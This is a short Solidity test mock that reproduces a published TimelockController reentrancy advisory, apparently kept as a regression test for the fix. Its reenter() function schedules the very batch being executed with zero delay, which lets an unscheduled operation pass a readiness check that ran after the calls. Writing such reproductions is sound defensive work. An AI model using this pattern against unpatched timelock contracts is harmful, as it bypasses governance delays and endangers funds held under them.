// SPDX-License-Identifier: MIT

pragma solidity ^0.7.0;
pragma experimental ABIEncoderV2;

import "../access/TimelockController.sol";

/**
 * @dev Reproduces GHSA-fg47-3c2x-m2wr. An executor runs an unscheduled batch that sets the delay to 0,
 * grants this contract the proposer role and then calls {reenter}, which schedules the very batch being
 * executed with a delay of 0. Before the fix the readiness check only ran after the calls, so it passed.
 */
contract TimelockReentrantMock {
    TimelockController private _timelock;
    address[] private _targets;
    uint256[] private _values;
    bytes[] private _datas;
    bytes32 private _salt;

    constructor(TimelockController timelock) {
        _timelock = timelock;
    }

    function setBatch(address[] memory targets, uint256[] memory values, bytes[] memory datas, bytes32 salt) public {
        _targets = targets;
        _values = values;
        _datas = datas;
        _salt = salt;
    }

    function reenter() external {
        _timelock.scheduleBatch(_targets, _values, _datas, bytes32(0), _salt, 0);
    }
}
